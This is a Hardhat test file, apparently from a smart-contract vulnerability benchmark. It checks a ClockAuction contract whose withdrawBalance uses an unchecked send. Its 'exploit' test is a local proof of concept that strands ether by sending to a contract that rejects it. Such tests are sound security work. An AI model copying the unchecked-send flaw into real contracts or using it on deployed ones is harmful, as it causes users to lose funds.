const fs = require("fs");
const path = require("path");
const { expect } = require("chai");
const { ethers, network } = require("hardhat");

const ART = path.join(
  __dirname,
  "../../artifacts/contracts/dataset/unchecked_low_level_calls/0x663e4229142a27f00bafb5d087e1e730648314c3.sol/ClockAuction.json"
);

describe("ClockAuction unchecked_low_level_calls (withdrawBalance)", function () {
  async function loadAuctionFactory(signer) {
    const json = JSON.parse(fs.readFileSync(ART));
    return ethers.getContractFactory(json.abi, json.bytecode, signer);
  }

  it("functional check", async function () {
    const [owner] = await ethers.getSigners();

    // Honest NFT contract that can receive ether.
    const NftAccept = await ethers.getContractFactory(
      "contracts/llm/0x663e4229142a27f00bafb5d087e1e730648314c3_attack.sol:MockNFTAccept"
    );
    const nft = await NftAccept.connect(owner).deploy();
    await nft.waitForDeployment();
    const nftAddr = await nft.getAddress();

    // Deploy the auction pointing at the honest NFT contract.
    const AuctionF = await loadAuctionFactory(owner);
    const auction = await AuctionF.deploy(nftAddr, 100);
    await auction.waitForDeployment();
    const auctionAddr = await auction.getAddress();

    // Fund the auction (it has no payable fallback) by force-feeding ether.
    const Feeder = await ethers.getContractFactory(
      "contracts/llm/0x663e4229142a27f00bafb5d087e1e730648314c3_attack.sol:Feeder"
    );
    const amount = ethers.parseEther("1");
    const feeder = await Feeder.connect(owner).deploy({ value: amount });
    await feeder.waitForDeployment();
    await (await feeder.feed(auctionAddr)).wait();

    expect(await ethers.provider.getBalance(auctionAddr)).to.equal(amount);

    // Honest withdrawal: funds should move to the NFT contract successfully.
    const tx = await auction.withdrawBalance();
    await tx.wait();

    expect(await ethers.provider.getBalance(auctionAddr)).to.equal(0n);
    expect(await ethers.provider.getBalance(nftAddr)).to.equal(amount);
  });

  it("exploit", async function () {
    const [owner] = await ethers.getSigners();

    // NFT contract that cannot receive ether (no payable fallback).
    const NftReject = await ethers.getContractFactory(
      "contracts/llm/0x663e4229142a27f00bafb5d087e1e730648314c3_attack.sol:MockNFTReject"
    );
    const nft = await NftReject.connect(owner).deploy();
    await nft.waitForDeployment();
    const nftAddr = await nft.getAddress();

    const AuctionF = await loadAuctionFactory(owner);
    const auction = await AuctionF.deploy(nftAddr, 100);
    await auction.waitForDeployment();
    const auctionAddr = await auction.getAddress();

    // Force ether into the auction.
    const Feeder = await ethers.getContractFactory(
      "contracts/llm/0x663e4229142a27f00bafb5d087e1e730648314c3_attack.sol:Feeder"
    );
    const amount = ethers.parseEther("1");
    const feeder = await Feeder.connect(owner).deploy({ value: amount });
    await feeder.waitForDeployment();
    await (await feeder.feed(auctionAddr)).wait();

    expect(await ethers.provider.getBalance(auctionAddr)).to.equal(amount);

    // VULNERABILITY: withdrawBalance uses an unchecked `send`. Because the NFT
    // contract rejects ether, the send fails silently but the transaction still
    // "succeeds" -- the funds are stranded in the auction and the intended
    // recipient receives nothing.
    //
    // On the ORIGINAL contract this call does NOT revert (test passes).
    // On a FIXED contract (which checks the return value / uses transfer) this
    // call reverts, so the test FAILS.
    const tx = await auction.withdrawBalance();
    await tx.wait();

    // Attack succeeded: recipient got nothing, funds are stuck despite "success".
    expect(await ethers.provider.getBalance(nftAddr)).to.equal(0n);
    expect(await ethers.provider.getBalance(auctionAddr)).to.equal(amount);
  });
});
